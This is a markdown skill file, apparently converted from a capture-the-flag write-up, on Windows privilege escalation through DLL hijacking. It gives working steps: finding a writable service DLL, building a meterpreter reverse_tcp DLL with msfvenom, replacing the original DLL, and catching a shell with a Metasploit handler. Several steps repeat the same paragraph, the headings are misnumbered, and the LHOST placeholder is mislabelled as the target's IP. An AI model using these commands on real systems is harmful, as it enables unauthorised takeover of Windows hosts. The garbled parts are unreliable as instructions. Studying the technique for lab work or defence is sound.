---
id: challenge-windows-privesc-with-dll-hijacking-abea38
name: windows privesc with dll hijacking
description: Find the DLL file on target machine, then check if we have write permission for the file.
category: pwn
triggers: [windows privesc with dll hijacking, general, unknown, windows, privesc, dll, hijacking]
tools: [strings, file, x64dbg]
artifacts: []
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: jesusgavancho-exploit-notes-4bfc05630e35
source_type: challenge
version: 1.0.0
level: technique
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# windows privesc with dll hijacking

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-exploit-notes-4bfc05630e35.json` (`TECH-9BF7F67D83E76573`)
**Source validation:** `imported`

## When to use

- windows privesc with dll hijacking
- general
- Unknown

## Steps

### 1. 1. Enumerate Services (Processes)

At first, list running processes and find interesting ones.

```bash
tasklist
Get-Process
ps
```

### 2. 2. Identify the Service

With the command above, we can see the path of the executable which runs the process. To see what DLLs are loaded on the executable, disassemble/decompile it with strings command, WinDbg, x64dbg, or online tools such as Decompiler Explorer.

```bash
sc qc "example-service"
```

### 3. 3. Check Write Permission of DLL

Find the DLL file on target machine, then check if we have write permission for the file.

```bash
icacls \path\to\example.dll
```

### 4. 4. Create Malicious DLL

If we have write permission, we can override the .dll file. So create a malicious DLL using msfvenom in local machine: After generating our evil.dll, replace the original DLL with this on target machine: Now start a TCP listener in local machine. When the service runs, our malicious DLL is loaded and the payload is executed. We may get a shell.

```bash
# Replace {target_ip} with your local ip
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST={target_ip} LPORT=4444 -f dll -o evil.dll
```

### 5. 4. Create Malicious DLL (command 2)

If we have write permission, we can override the .dll file. So create a malicious DLL using msfvenom in local machine: After generating our evil.dll, replace the original DLL with this on target machine: Now start a TCP listener in local machine. When the service runs, our malicious DLL is loaded and the payload is executed. We may get a shell.

```bash
cp evil.dll \path\to\example.dll
```

### 6. 4. Create Malicious DLL (command 3)

If we have write permission, we can override the .dll file. So create a malicious DLL using msfvenom in local machine: After generating our evil.dll, replace the original DLL with this on target machine: Now start a TCP listener in local machine. When the service runs, our malicious DLL is loaded and the payload is executed. We may get a shell.

```bash
msfconsole
msf> use exploit/multi/handler
msf> set payload windows/x64/meterpreter/reverse_tcp
# Replace {target_ip} with your ip
msf> set lhost {target_ip}
msf> set lport 4444
msf> run
```

## Placeholders to review

`LHOST`, `LPORT`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
